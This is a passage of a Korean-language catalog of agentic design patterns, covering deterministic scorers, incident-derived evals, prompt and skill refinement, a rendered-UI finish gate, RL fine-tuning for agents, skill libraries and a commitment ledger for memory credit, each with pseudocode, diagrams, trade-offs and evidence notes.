judge 대신 결정적 채점기를 루프에 넣는다. 채점기는 관찰 가능하고 열거된 특징을 세고, 총점뿐 아니라 각 하위 점수 옆에 원시 개수를 돌려준다. 채점기는 결정적이고, 이름 붙은 하위 점수로 분해되며, 로컬에서 무료로 돌고, 저자 판정이 아닌 스타일 측정만 보고한다. 에이전트는 점수가 기준 이상이 되거나 예산이 다할 때까지 채점하고, 가장 큰 위반 개수를 찾아 그 특징만 고친다. '"hype": 5'는 단어 다섯 개를 지우라고 알려 주지만 '87% likely AI'는 아무것도 알려 주지 않음. 이는 코딩 에이전트가 linter, type checker, 실패 테스트에서 얻는 피드백과 같은 형태임.

### When to use

- 에이전트가 출력을 내보내기 전에 자기 출력의 품질 속성을 판단해야 함
- 같은 입력에 항상 같은 판정이 필요함
- 판정을 테스트나 CI 게이트에서 assert하고 싶음

### Avoid when

- 품질 속성이 실제로 의미 판단을 요구함(사실 정확성, 대상에 맞는 어조)
- '좋음'의 관찰 가능한 특징을 열거할 방법이 없음

### Trade-offs: Pros

- 재현 가능: 테스트에서 assert하고 CI 게이트로 쓰며 실행 간, 시간 간 비교 가능
- 실행 가능: 바꿀 대상을 구체적으로 짚어 수정 루프에 기울기를 줌
- 저렴하고 오프라인: 토큰 비용과 지연이 없어 매 반복마다 실행 가능
- 감사 가능: 누구나 규칙을 읽고 명시적으로 반대할 수 있음

### Trade-offs: Cons

- 세기로 정한 것만 측정함. 열거한 특징 밖의 실패에는 눈이 멂
- Goodhart 위험이 실제로 직접 있음. 반복 횟수를 제한하고 기준을 최대치보다 충분히 낮게 둘 것
- 해석하려면 보정용 코퍼스가 필요해 초기 작업이 듦
- 의미, 진실, 대상 적합성은 말해 주지 않음. 최고 점수도 쓸모없는 글일 수 있음
- 관례가 바뀌면 규칙을 유지 보수해야 함

### How to use it

1. **속성을 좋게 또는 나쁘게 만드는 특징을 나열해요.** 가능한 한 좁은 도메인에서 나열해요. 이것이 실제 작업이고, 도메인마다 달라요.
2. **산출물을 ****`{score, sub_scores, counts}`****로 바꾸는 순수 함수를 작성해요.** 네트워크도, 모델도 쓰지 않아요.
3. **총점만이 아니라 counts도 공개해요.** counts가 실제로 행동할 수 있는 부분이에요. 총점은 게이팅에만 써요.
4. **에이전트가 작업 중에 호출할 수 있는 도구로 공개해요** (MCP 서버, CLI, 라이브러리 함수). 그러면 사람 없이 루프가 닫혀요.
5. **이 값으로 게이팅해요.** 결정적이기 때문에 임계값을 테스트나 CI 검사에 둘 수 있어요.
6. **실제 코퍼스로 보정하고 분포를 공개해요.** 그래야 점수에 기준점이 생겨요. 기준선이 없는 0-100 점수만으로는 해석할 수 없어요.

잘 맞는 경우: 스타일과 가독성 검사, 형식과 스키마 준수, 전문 용어와 얼버무림 표현의 밀도, 필수 요소의 존재, 구조 반복. 잘 맞지 않는 경우: 사실 정확성, 새로움, 독자 적합성. 이런 경우에는 모델이나 사람을 유지해요.

### Evidence

- **근거 등급:** `low`
- **가장 가치 있는 발견:**
  - 이런 점수기 하나를 실제 제품 랜딩 페이지 239개 코퍼스에 적용했어요. 결과 분포는 안정적이었어요(중앙값 79/100). 또한 직관과 다른 주요 특징이 드러났어요. **hero 섹션의 82%(195/239)에는 구체적인 숫자가 전혀 없어요.** 반면 널리 가정하는 "과장 단어" 신호는 7%에서만 나타났어요. em-dash 밀도도 비슷하게 작은 일부에서만 나타났어요. 분해한 점수기는 이것을 찾아요. 불투명한 단일 확률은 찾지 못해요. 공개 데이터셋과 방법: [https://gist.github.com/parweb/5ed569ba76c365f7b789a979ad6090e7](https://gist.github.com/parweb/5ed569ba76c365f7b789a979ad6090e7)
  - 같은 코퍼스는 *작성자가 아니라 스타일*을 본다는 관점이 왜 핵심인지 보여 줘요. `stripe.com`은 61점을 받았지만, 분명히 전문가가 썼어요. 낮은 점수는 *글이 평범하게 읽힌다*는 뜻이에요. *생성되었다*는 뜻이 절대 아니에요.
- **검증되지 않음 / 불명확:** 이 루프를 닫으면 사람이 판단한 출력 품질이 측정 가능하게 좋아지는지, 아니면 주로 에이전트가 지표를 맞추도록 배우는지 알 수 없어요(아래 Goodhart 위험 참고). LLM-judge 루프와 비교한 통제 실험은 아직 없어요.

### References

- 참조 구현, MIT, 오프라인, 모델 호출 없음: [https://github.com/parweb/mcp-ai-slop-checker](https://github.com/parweb/mcp-ai-slop-checker)
- 보정용 코퍼스: 랜딩 페이지 239개를 채점했어요. 공개 CSV와 방법을 함께 제공해요: [https://gist.github.com/parweb/5ed569ba76c365f7b789a979ad6090e7](https://gist.github.com/parweb/5ed569ba76c365f7b789a979ad6090e7)
- 같은 취지의 관련 항목: 에이전트 피드백으로 쓰는 linter, 타입 검사기, property-based 테스트. 같은 결정론적 신호 논리를 코드에 적용한 것이에요.

---

## Incident-to-Eval Synthesis

`incident-to-eval-synthesis` · [View Original →](https://agentic-patterns.com/patterns/incident-to-eval-synthesis/)

> 각 프로덕션 인시던트를 pass/fail 기준이 있는 실행 가능한 eval 케이스로 바꾸고, 이후 릴리스를 그 케이스로 게이트함.

### Diagrams & Code

```javascript
incident = ingest_incident(ticket_id)
case = build_eval_case(
  prompt=redact(incident.prompt),
  tools=incident.tool_trace,
  expected=define_acceptance_criteria(incident)
)

suite.add(case, labels=["incident", incident.severity])
if not suite.run(candidate_policy).pass(case.id):
    block_release(candidate_policy)
```

### Problem

많은 팀이 에이전트 평가를 돌리지만, eval 스위트는 프로덕션의 실제 실패에서 멀어진다. 인시던트는 운영상 해결되지만 정확한 실패 방식이 지속적인 회귀 테스트로 바뀌는 일은 드물다. 그 결과 인시던트가 반복되고 낡은 벤치마크 세트로 잘못된 확신이 생긴다.

### Solution

모든 프로덕션 인시던트를 하나 이상의 실행 가능한 eval 케이스로 바꾸고, 이후 변경을 그 케이스로 게이트한다. 입력, 컨텍스트, 도구 trace, 출력, 영향 같은 인시던트 산출물을 수집한다. 민감 데이터를 정규화하고 최소 재현 시나리오를 만든 뒤, 기대 동작을 객관적 pass/fail 기준으로 적는다. 케이스를 severity와 owner 메타데이터와 함께 평가 코퍼스에 넣고, CI와 릴리스 게이트에서 실행한다. 처음에는 P0 인시던트만 릴리스를 막고 P1/P2는 경고로 둔다.

### When to use

- 운영상 해결한 뒤에도 프로덕션 인시던트가 재발함
- eval 스위트가 프로덕션에서 본 실패와 멀어짐
- 입력, 도구 trace, 출력 같은 인시던트 산출물을 수집할 수 있음

### Avoid when

- 프로덕션 트래픽이나 인시던트 이력이 아직 없음
- 인시던트 데이터를 안전하게 수집하거나 가릴 수 없음
- 팀이 인시던트마다 분류 부담을 감당할 수 없음

### Trade-offs: Pros

- eval을 실제 위험에 맞춤
- 운영 학습이 시간이 지날수록 쌓임

### Trade-offs: Cons

- 분류 부담이 늘어남
- 인시던트 데이터 수집에 규율이 필요함

### How to use it

- P0(치명적) 인시던트만으로 시작하고, 단계별 차단을 써요. 처음에는 P0 eval만 릴리스를 막고, P1/P2는 경고만 해요.
- 인시던트 종료 기준에 연결된 eval 케이스를 필수로 넣어요.
- 두 가지 지표를 추적해요: 인시던트 재발률과 릴리스 전 eval 포착률.
- 실행 시간을 관리할 수 있게, 인시던트에서 나온 중복 테스트를 주기적으로 정리하거나 합쳐요.

### Evidence

- **근거 등급:** `low`
- **가장 가치 있는 발견:**
  - 비난 없는 postmortem 문화는 인시던트 지식을 기록하는 확립된 관행이에요. 하지만 실행 가능한 케이스가 아니라 글로 쓴 조치 항목에서 멈춰요.
  - 벤더의 evals 가이드(Anthropic)는 pass/fail 채점 기준이 있는 실행 가능한 eval 케이스를 만드는 방법을 설명해요. 이 케이스를 인시던트에서 끌어내는 것은 이 패턴이 그 가이드를 확장한 부분이에요.
- **검증되지 않음 / 불분명:** 인시던트에서 만든 에이전트 eval을 처음부터 끝까지 기록한 공개 자료는 아직 없어요. 이 패턴의 이전 버전에는 출처 없는 도입률과 성공률 통계가 있었어요. 지금은 그 통계를 지웠어요.

### References

- 주요 출처: [Define success criteria and build evaluations (Anthropic docs)](https://platform.claude.com/docs/en/test-and-evaluate/develop-tests) - 실행할 수 있는 eval 케이스와 채점 기준이에요. incident를 케이스로 바꾸는 단계는 이 패턴이 직접 더한 확장이에요.
- [Postmortem Culture (Google SRE Book)](https://sre.google/sre-book/postmortem-culture/) - 루프에서 incident를 기록하는 절반과 가까운 실천 방법이에요.
- [https://martinfowler.com/articles/practical-test-pyramid.html](https://martinfowler.com/articles/practical-test-pyramid.html)

---

## Iterative Prompt & Skill Refinement

`iterative-prompt-skill-refinement` · [View Original →](https://agentic-patterns.com/patterns/iterative-prompt-skill-refinement/)

> 피드백 채널, 편집 가능한 프롬프트 문서, 로그 기반 스킬 수정, 사용량 대시보드를 결합해 에이전트 프롬프트와 스킬을 지속적으로 개선함.

### Diagrams & Code

```mermaid
graph TD
    A[Workflow Runs] --> B[Feedback Channel: #ai]
    A --> C[Owner Edits Prompts]
    A --> D[Datadog Logs → Claude]
    A --> E[Dashboards: Metrics]

    B --> F[Identify Issues]
    C --> F
    D --> F
    E --> F

    F --> G[Update Prompts/Skills]
    G --> A

    style B fill:#e8f5e9,stroke:#388e3c,stroke-width:2px
    style E fill:#e3f2fd,stroke:#1976d2,stroke-width:2px
```

```python
# After each workflow run, include link
workflow_result = {
    "output": "...",
    "prompt_link": "https://notion.so/prompt-abc123"
}
```

### Problem

에이전트 사용은 프롬프트, 스킬, 도구의 빈틈을 드러낸다. 하지만 이를 체계적으로 개선하는 방법이 필요하다. 워크플로가 실패하거나 최적이 아니게 동작하면 피드백을 수집하고 반복할 여러 메커니즘이 필요하다. 단일 방법으로는 부족하며 다각적인 개선 전략이 필요하다.

### Solution

서로 보완하는 여러 개선 메커니즘을 함께 운영한다. 1) 응답형 피드백(주요): 전용 내부 채널을 모니터링하고 워크플로 상호작용을 매일 훑어봄. 2) 소유자 주도 개선(보조): 프롬프트를 편집 가능한 문서(원문은 Notion)에 두고 워크플로 출력에 프롬프트 링크를 포함함. 3) Claude 보강 개선(특화): 관측 통합(원문은 MCP를 통한 Datadog)으로 실행 로그를 스킬 저장소로 가져오고, 중앙 AI 팀이 플랫폼 스킬을 관리함. 4) 대시보드 추적(정량): 워크플로 실행 빈도, 오류, 스킬 로드 횟수를 추적해 데이터 기반으로 우선순위를 정함. 이 접근은 인간 피드백이 정렬에 필수라는 RLHF 연구와 AI 보조 피드백이 규모를 가능하게 한다는 RLAIF 연구에 근거함.

### When to use

- 많은 내부 사용자가 에이전트 워크플로를 프로덕션에서 사용함
- 프롬프트와 스킬이 단일 리뷰로는 잡을 수 없는 방식으로 실패함
- 워크플로 실행, 오류, 도구 사용을 로그로 남길 수 있음

### Avoid when

- 워크플로가 잘 이해되어 있어 결정적 코드로 만들 수 있음
- 피드백과 대시보드를 모니터링할 시간이 있는 사람이 없음

### Trade-offs: Pros

- 다층적: 각 메커니즘이 놓치는 문제를 잡음
- 지속적: 일회성이 아니라 항상 개선함
- 접근성: 누구나 개선에 기여 가능
- 데이터 기반: 대시보드로 중요한 것의 우선순위를 정함
- 스킬 공유: 중앙 팀이 플랫폼 수준 스킬을 관리 가능

### Trade-offs: Cons

- 만능 해법 없음: 어떤 메커니즘도 뺄 수 없음
- 유지 부담: 관리할 시스템이 여러 개
- 권한 복잡성: 균형 잡힌 편집 권한 필요
- 알림 피로: 신호가 너무 많으면 압도됨

### How to use it

**구현 체크리스트:**

- [ ] **피드백 채널**: 에이전트 문제를 위한 내부 Slack/Discord
- [ ] **수정 가능한 프롬프트**: 코드가 아니라 Notion/문서에 저장
- [ ] **프롬프트 링크**: 모든 워크플로 출력에 포함
- [ ] **로그 접근**: MCP 통합이 있는 Datadog/관측 도구
- [ ] **대시보드**: 워크플로 실행, 오류, 도구 사용을 추적

**개선 워크플로:**

(코드는 위 Diagrams & Code에 있어요)

**발견 전략:**

- **매일**: 피드백 채널을 훑어보고, 워크플로 상호작용을 검토
- **매주**: 대시보드 지표에서 오류 급증을 검토
- **필요할 때**: 특정 문제가 보고되면 로그를 가져옴
- **분기마다**: 프롬프트/스킬을 종합적으로 점검

**실행 후 평가 (다음 단계):**

각 실행 후 주관적 평가를 포함해요:

- 이 워크플로가 효과적이었나요?
- 무엇이 있었으면 더 좋았을까요?
- 사람이 개입해서(Human-in-the-loop) 발전 방향을 조금씩 이끌어요

### References

- [Building an internal agent: Iterative prompt and skill refinement](https://lethain.com/agents-iterative-refinement/) - Will Larson (2026년 1월, 글에는 고용주 이름이 없어요)
- [Best practices for Claude Code](https://code.claude.com/docs/en/best-practices) - [CLAUDE.md](http://claude.md/)와 skills를 시간을 두고 반복해서 고치고, 더 이상 쓸모가 없는 부분을 정리하는 방법에 대한 독립적인 벤더 측 가이드예요
- [Constitutional AI: Harmlessness from AI Feedback](https://arxiv.org/abs/2212.08073) - Bai et al. (arXiv, 2022)
- [Reflexion: Language Agents with Verbal Reinforcement Learning](https://arxiv.org/abs/2303.11366) - Shinn et al. (NeurIPS, 2023)

이 패턴은 [Dogfooding with Rapid Iteration for Agent Improvement](../principles/dogfooding-with-rapid-iteration-for-agent-improvement.md)(에이전트로 직접 만들면서 에이전트를 개선하는 짝 원칙)와 달라요. [Rich Feedback Loops](https://rich-feedback-loops.md/)(한 세션 안에서 기계가 읽을 수 있는 도구 피드백)와도 달라요. 이 패턴은 실행과 실행 사이에 prompts와 skills를 둘러싼 조직 차원의 루프예요.

---

## Rendered UI Finish Gate

`rendered-ui-finish-gate` · [View Original →](https://agentic-patterns.com/patterns/rendered-ui-finish-gate/)

> 에이전트가 만든 인터페이스를 병합 전에 의도한 디자인 계약, 필수 상태, 상호작용 의미, 렌더링 결과와 대조해 검증함.

### Diagrams & Code

```javascript
contract = read_design_contract(change)
states = enumerate_required_states(change)
implementation = inspect_source(change)
rendered = render_at_viewports(change, contract.viewports)

findings = []
findings += check_tokens_and_hierarchy(implementation, contract)
findings += check_state_coverage(implementation, states)
findings += check_interactions(rendered, contract)
findings += check_responsive_rendered_output(rendered, contract)

return verdict(findings, evidence=findings.evidence)
```

### Problem

코딩 에이전트는 컴파일되고 단위 테스트를 통과하지만 일반적이거나 불완전하거나 오해를 부르는 인터페이스를 내놓을 수 있다. 흔한 실패는 로딩/오류 상태 누락, 동작하지 않는 컨트롤, 토큰 드리프트, 접근 불가능한 포커스 동작, 목표 너비에서 렌더링해 보지 않은 반응형 레이아웃이다. 소스만 보는 리뷰로는 이 문제를 모두 안정적으로 찾을 수 없다.

### Solution

구현 후 병합 전에 범위가 정해진 finish gate를 둔다. 게이트는 렌더링된 인터페이스를 작은 디자인 계약과 비교하고 동작과 시각 증거를 모두 확인한다. 1) 계약 확인: 의도한 위계, 콘텐츠 모델, 토큰, 반응형 규칙, 플랫폼 제약을 파악. 2) 상태 확인: 로딩, 빈 상태, 오류, 비활성, 포커스, 성공, 권한 상태를 나열하고 실행. 3) 상호작용 확인: 보이는 컨트롤의 실제 핸들러, 키보드 경로, 레이블, 포커스, 탐색/제출 동작을 검증. 4) 렌더 확인: 대표 뷰포트 크기에서 페이지를 보고 일반 템플릿이 아닌 계약과 비교. 5) 완료 판정: 증거, 심각도, 차단 문제별 최소 수정을 포함한 구체적 결과를 보고. 게이트는 제품별 시각 취향과 분리되어, 누락된 동작과 근거 없는 주장을 먼저 차단하고 시각 품질 결과는 사람이 검토하도록 기록함.

### When to use

- 에이전트가 사용자 대상 인터페이스를 변경함
- 코드 리뷰로는 시각적 회귀를 잡기 어려움
- 인터페이스에 비동기, 빈 상태, 오류, 반응형 상태가 여러 개 있음

### Avoid when

- 변경이 전적으로 비시각적임
- 검사할 렌더링 또는 상호작용 결과가 없음

### Trade-offs: Pros

- 컴파일 검사와 소스 리뷰가 놓치는 실패를 찾음
- UI 리뷰를 반복 가능하게 함
- 필수 상태와 상호작용 의미를 보이게 유지함
- 모호한 품질 점수 대신 실행 가능한 증거를 만듦

### Trade-offs: Cons

- 렌더링과 리뷰 시간이 늘어남
- 대표 테스트 데이터와 뷰포트 선택이 필요함
- 시각 비교에 리뷰어 편향이 들어갈 수 있음
- 모든 문제를 결정적 규칙으로 줄일 수는 없음

### How to use it

- 사용자에게 보이는 웹 UI나 네이티브 UI를 바꾸는 pull request에는 이 게이트를 필수로 걸어요.
- 계층 구조, 상태, 반응형 동작이 불분명하면, 구현 에이전트에게 코딩 전에 디자인 계약을 작성하거나 업데이트하라고 요청해요.
- 첫 번째 검사는 결정적으로 유지해요. 변경된 파일을 검사하고, 도달 가능한 상태를 나열하고, 대표 경로를 렌더링하고, 발견 사항을 변경에 첨부해요.
- 누락된 상태, 동작하지 않는 컨트롤, 깨진 키보드 경로, 토큰 위반은 merge 차단 사유로 다뤄요. 주관적인 다듬기는 계약에 명시되지 않았다면 리뷰 항목으로 다뤄요.
- 프로젝트에 감사 기록이 필요하면, 렌더링 증거와 판정을 pull request와 함께 저장해요.

Known implementations

- [UIZZE anti-ui-slop Skill](https://github.com/uizze/uizze/tree/main/skills/anti-ui-slop) -- 코딩 에이전트의 UI 변경에 계약, 상태, 상호작용, 렌더링 결과 검사를 적용하는 구현이에요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:** 소스 검사는 동작하지 않는 컨트롤과 빠진 분기를 잡아요. 렌더링 검사는 소스 검사가 놓치는 레이아웃과 상태 오류를 드러내요. 글로 쓴 계약은 리뷰 기준을 반복할 수 있게 해요.
- **검증되지 않음 / 불분명:** 가장 좋은 viewport 조합, 심각도 기준, 사람 리뷰의 양은 제품과 플랫폼에 따라 달라요.

### References

- [UIZZE anti-ui-slop Skill](https://github.com/uizze/uizze/tree/main/skills/anti-ui-slop) -- 공개된 주요 구현이에요.
- [UIZZE public design contract](https://github.com/uizze/uizze/blob/main/DESIGN.md) -- 토큰, 타이포그래피, 상태, 반응형 동작, 완료 기준을 다루는 계약 예시예요.
- [Web Content Accessibility Guidelines (WCAG)](https://www.w3.org/WAI/standards-guidelines/wcag/) -- 상호작용과 접근성 요구 사항에 대한 중립적인 참고 자료예요.

---

# Learning & Adaptation (학습 & 적응)

패턴 7개

---

## Agent Reinforcement Fine-Tuning

`agent-reinforcement-fine-tuning` · [View Original →](https://agentic-patterns.com/patterns/agent-reinforcement-fine-tuning/)

### Flow (ASCII)

```text
Sample ──▶ Model ──▶ Tool Call? ──▶ Your Endpoint
              ▲          │              │
              │          ▼              ▼
              │     Final Answer   Add to Context
              │          │              │
              │          ▼              │
              │      Grader ◀───────────┘
              │          │
              └── Reward ┘

[End-to-end training with real tools]
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Training Sample] --> B[Model Rollout]
          B --> C{Tool Call?}
          C -->|Yes| D[Call Tool Endpoint]
          D --> E[Add Response to Context]
          E --> B
          C -->|No| F[Final Answer]
          F --> G[Grader Evaluates]
          G --> H[Reward Signal]
          H --> I[Update Weights]
```

### Example

```python
client.fine_tuning.jobs.create(
    model="gpt-4o",
    method="rft",
    rft={
        "tools": [{"url": "https://api/search"}],
        "grader": {"type": "model", "model": "gpt-4o"},
        "hyperparameters": {"compute_multiplier": 1}
    }
)
```

### Problem

기본 모델은 분포 이동과 비효율적인 도구 사용으로 인해 도메인 특화 작업에서 성능이 떨어짐

### Solution

실제 도구 호출, 커스텀 그레이더, 다단계 강화학습으로 에이전트 작업에 대해 모델을 엔드투엔드로 학습

### When to use

- 기본 모델과의 분포 이동
- 비효율적인 도구 사용 패턴
- 100-1000개의 품질 샘플이 있을 때

### Trade-offs: Pros

- 엔드투엔드 최적화
- 샘플 효율적 (100-1000 샘플)

### Trade-offs: Cons

- 인프라 복잡성
- 신중한 보상 엔지니어링 필요

---

## Compounding Engineering Pattern

`compounding-engineering-pattern` · [View Original →](https://agentic-patterns.com/patterns/compounding-engineering-pattern/)

### Flow (ASCII)

```text
┌─────────────────────────────────────────────────────┐
│               COMPOUNDING LOOP                      │
│                                                     │
│  Build ──▶ Learn ──▶ Codify ──▶ Easier Build       │
│    ▲                               │                │
│    └───────────────────────────────┘                │
│                                                     │
│  Outputs: CLAUDE.md, /commands, hooks, subagents   │
└─────────────────────────────────────────────────────┘
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Build Feature] --> B[Document Learnings]
          B --> C[Codify into Prompts]
          C --> D[Next Feature]
          D --> E[Easier Build]
          E --> A
```

### Example

```markdown
# After completing feature:
1. Update CLAUDE.md with patterns
2. Create /test-with-validation command
3. Add pre-commit hook for edge cases
4. Build security-review subagent
```

### Problem

기존 엔지니어링은 수확 체감; AI 에이전트가 학습을 코드화하지 않아 같은 실수 반복.

### Solution

각 기능 개발 시 학습 내용을 프롬프트, 커맨드, 훅에 코드화하여 다음 기능을 더 쉽게 만듦.

### When to use

- AI 에이전트로 기능 개발 시
- 새 팀원 온보딩 시
- 에이전트가 같은 실수를 반복할 때

### Trade-offs: Pros

- 시간이 지날수록 생산성 가속화
- 개인을 넘어 지식 보존
- 에이전트와 인간 온보딩 개선

### Trade-offs: Cons

- 초기 문서화 시간 필요
- 프롬프트 비대화 위험
- 확장 가능한 에이전트 시스템 필요

---

## Skill Library Evolution

`skill-library-evolution` · [View Original →](https://agentic-patterns.com/patterns/skill-library-evolution/)

### Flow (ASCII)

```text
Ad-hoc ──▶ Save ──▶ Reusable ──▶ Documented ──▶ Capability
  │         │          │            │              │
  └─────────┴──────────┴────────────┴──────────────┘
                    skills/
              ├── sentiment.py
              ├── pdf_convert.py
              └── api_summary.py
```

### Flow (Mermaid)

```mermaid
graph LR
          A[Ad-hoc Code] --> B[Save Working Solution]
          B --> C[Reusable Function]
          C --> D[Documented Skill]
          D --> E[Agent Capability]
```

### Concept

```python
# Session 1: Save working solution
with open("skills/sentiment.py", "w") as f:
    f.write(working_code)

# Session N: Reuse existing skill
from skills.sentiment import analyze
result = analyze(text)  # no rediscovery
```

### Problem

에이전트가 세션마다 비슷한 문제를 해결하지만 매번 솔루션을 재발견해야 함. 토큰 낭비

### Solution

작동하는 코드를 skills/ 디렉토리에 재사용 가능한 함수로 저장. 시간이 지남에 따라 문서화되고 테스트된 기능으로 발전

### When to use

- 세션 간 반복적인 문제 해결
- 조직이 에이전트 역량 축적 원할 때
- 코드 재사용이 가치 있을 때

### Trade-offs: Pros

- 시간에 따른 역량 축적
- 토큰 소비 감소

### Trade-offs: Cons

- 조직화하는 노력 필요
- 스킬이 오래될 수 있음

---

## Variance-Based RL Sample Selection

`variance-based-rl-sample-selection` · [View Original →](https://agentic-patterns.com/patterns/variance-based-rl-sample-selection/)

### Flow (ASCII)

```text
Score
1.0 ●━━━━●━━━━●━━━━●     ← Always correct (no learning)
    ┃
0.5 ┃  ●━━●━━●           ← HIGH VARIANCE (train here!)
    ┃  ┃  ▼
0.0 ●━━●━━━━●━━━━●━━━●   ← Always wrong (no learning)
    └──┴──┴──┴──┴──┴──▶
       Sample Index

Legend: ● best │ ━ mean │ ▼ variance range
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Dataset] --> B[Run 3-5 Baselines]
          B --> C[Plot Variance]
          C --> D{Variance > 0?}
          D -->|Yes| E[Train on this]
          D -->|No| F[Skip sample]
```

### Example

```python
# Run multiple evals per sample
for sample in dataset:
    scores = [agent.eval(sample) for _ in range(3)]
    variance = np.var(scores)
    if variance > 0.01 and 0 < np.mean(scores) < 1:
        high_variance_samples.append(sample)
```

### Problem

분산이 0인 샘플(항상 정답 또는 항상 오답)은 학습 신호를 제공하지 않아 RL 훈련에서 컴퓨팅 낭비

### Solution

샘플당 여러 번 기준 평가 실행, 분산 플롯, 모델이 때때로 성공하는 고분산 샘플 우선순위

### When to use

- 제한된 예산의 RL 훈련
- 데이터셋에 해결됨/해결불가 샘플이 많을 수 있음
- 개선 잠재력 추정 필요

### Trade-offs: Pros

- 데이터 효율성 - 학습 가능한 샘플에 집중
- 예측 가능 - 훈련 전 잠재력 추정

### Trade-offs: Cons

- 선행 평가 비용 (3-5배 기준선)
- 훈련 중 분산 변화

---

---

## Commitment Ledger with Reality-Gated Credit

`commitment-ledger-reality-gated-credit` · [View Original →](https://agentic-patterns.com/patterns/commitment-ledger-reality-gated-credit/)

> 에이전트의 약속을 기록하고, 외부에서 검증 가능한 결과가 확정된 뒤에만 검색된 메모리에 credit을 부여함.

### Diagrams & Code

```javascript
commitment = ledger.open({
  goal,
  retrieved_ids,
  planned_action,
  success_condition
})

result = act(planned_action)
outcome = verifier.wait_for_signal(result, success_condition)

ledger.close(commitment.id, outcome)
memory.credit(
  retrieved_ids,
  reward=outcome.score,
  provenance=outcome.provenance
)
```

### Problem

에이전트는 답을 생성한 직후 메모리를 쓰거나 휴리스틱을 갱신하는 경우가 많아 학습 신호가 약하다. 그럴듯한 답이 성공한 것처럼 기록되고, 최종 행동이 실패해도 검색된 메모리가 credit을 받는다. 인간 리뷰, 테스트, 프로덕션 장애, 실제 답장이 행동에 영향을 준 메모리 기록과 연결되지 않아, 이후 에이전트가 어떤 약속이 예측이고 확정 사실이고 미검증인지 감사할 수 없다. 결과적으로 메모리는 진실보다 확신을 더 빨리 쌓는다.

### Solution

검색과 메모리 갱신 사이에 commitment ledger를 추가한다. 1) 행동 전에 목표, 검색된 메모리나 컨텍스트 ID, 계획한 행동, 기대 성공 조건을 기록. 2) 코드 변경, 이메일, 리서치 답변, 배포, 티켓 갱신, 도구 호출 등 행동을 평소대로 실행. 3) 테스트 통과, PR 병합, 사용자 확인, 장애 해결, 벤치마크 결과, 지원 답장 등 실제 결과를 기다림. 4) provenance 등급과 함께 commitment를 정산하고 그 정산으로만 메모리 credit을 갱신. 등급은 self-graded(약한 사전값), runtime(로컬 도구·테스트·평가기), external(외부 세계의 응답), owner(책임자의 명시적 수락/거부)이며, '에이전트가 도움이 될 것이라 예측함'과 '현실이 도움이 됐음을 확인함'을 분리함.

### When to use

- 다단계 에이전트 작업
- 명확한 성공 또는 실패 신호
- 감사 가능한 학습 이력 필요

### Avoid when

- 일회성 답변
- 관찰 가능한 결과 없음
- 보존 정책이 없는 매우 민감한 데이터

### Trade-offs: Pros

- 검증되지 않은 자기 믿음이 고신뢰 메모리가 되는 것을 막음
- 검색된 컨텍스트에서 행동, 결과까지 감사 가능한 사슬을 만듦
- 증거 기록을 지우지 않고 실패를 재사용 가능하게 함
- 실제 답이 몇 분, 며칠, 몇 주 뒤에 와도 지연 학습을 지원함

### Trade-offs: Cons

- 열린 commitment를 위한 영속 저장소 필요
- 결과를 commitment에 다시 연결할 검증기나 인간 프로세스 필요
- credit이 정산을 기다리므로 고신뢰 학습에 지연이 생김
- 정성 리뷰를 넣지 않으면 측정 쉬운 결과에 과적합될 수 있음

### How to use it

에이전트가 같은 환경에서 반복해서 일하고, 나중에 현실에서 그 행동이 도움이 되었는지 확인할 수 있을 때 이 패턴을 써요.

구현 체크리스트:

- 감사 가능성을 지키는 가장 작은 commitment 기록을 정의해요: 목표, 가져온 context ID, 계획한 행동, 예상 결과.
- 정산되지 않은 commitment를 독립된 1급 항목으로 다뤄요. 이것이 조용히 검증된 기억이 되지 않게 해요.
- 자체 평가에는 약한 credit을 주고, runtime, 외부, 또는 owner가 검증한 결과에는 더 강한 credit을 줘요.
- 부정적인 결과도 저장해요. 실패한 commitment는 나중에 의미가 비슷한 작업이 나올 때 유용한 반례가 돼요.
- 정산된 commitment를 주기적으로 더 높은 수준의 지침으로 요약해요. 하지만 원래 근거로 가는 링크는 유지해요.

일반적인 적용 예:

- 과거 수정 사례를 가져온 다음, 테스트, CI, 리뷰, merge 상태로 credit을 정산하는 coding agent.
- 이전 노트를 인용한 다음, 사람의 승인이나 이후 재사용으로 credit을 정산하는 research agent.
- 완화 조치를 제안한 다음, 장애 지표나 postmortem으로 credit을 정산하는 operations agent.

### Evidence

- **근거 등급:** `low`
- **출처 주의:** 지금까지 구현은 패턴 작성자 본인의 저장소 하나뿐이에요. 이 저장소의 구현 엔진은 비공개예요(README에 "the engine source is private"라고 써 있어요). 그래서 메커니즘은 자체 보고이고 검증할 수 없어요. 이 파일도 작성자 본인 자료를 출처로 해요.
- **가장 유용한 발견:**
  - Reflexion은 명시적인 에피소드 피드백이 모델 가중치를 바꾸지 않고도 반복 작업 성능을 높일 수 있음을 보여 줘요.
  - SWE-bench 방식의 평가는 실제 저장소 테스트가 코딩 에이전트의 정산 신호로서 가치가 있음을 보여 줘요.
  - SRE 포스트모템 관행은 감사하지 않은 기억에 기대지 않고, 실제 결과를 오래 남는 학습 자료로 바꾸는 방식을 뒷받침해요.
  - 그 구현과 별개로, 결과에 따라 메모리의 효용을 업데이트하는 방식은 활발히 쓰이는 기법이에요. MemRL은 LLM을 고정한 채로 작업 결과에 따라 메모리별 효용 점수를 업데이트해요([arXiv 2601.03192](https://arxiv.org/abs/2601.03192)).
- **검증 안 됨 / 불분명:** 검색한 여러 메모리에 부분 기여도를 어떻게 나눌지는 구현마다 달라요. 참조 구현에는 아직 반사실(counterfactual) 테스트 장치가 없어요.

### References

- AccInt는 이 패턴을 구현 예시로 사용해요: [https://github.com/maxbaluev/accreted-intelligence](https://github.com/maxbaluev/accreted-intelligence) (클로즈드 소스 엔진, 자체 보고 결과)
- Reflexion: Language Agents with Verbal Reinforcement Learning: [https://arxiv.org/abs/2303.11366](https://arxiv.org/abs/2303.11366)
- MemRL: Self-Evolving Agents via Runtime Reinforcement Learning on Episodic Memory: [https://arxiv.org/abs/2601.03192](https://arxiv.org/abs/2601.03192) - 결과 기반 메모리 효용 업데이트가 현재 활발히 쓰이는 기법이라는 독립적인 근거예요. [Memory Reinforcement Learning (MemRL)](https://memory-reinforcement-learning-memrl.md/)과는 달라요. MemRL은 하나의 메모리 시스템 안에서 효용 점수를 학습해요. 이 패턴의 기여는 commitment ledger와 provenance tier예요. 이 둘이 credit을 적용할 수 있는 시점을 제한해요.
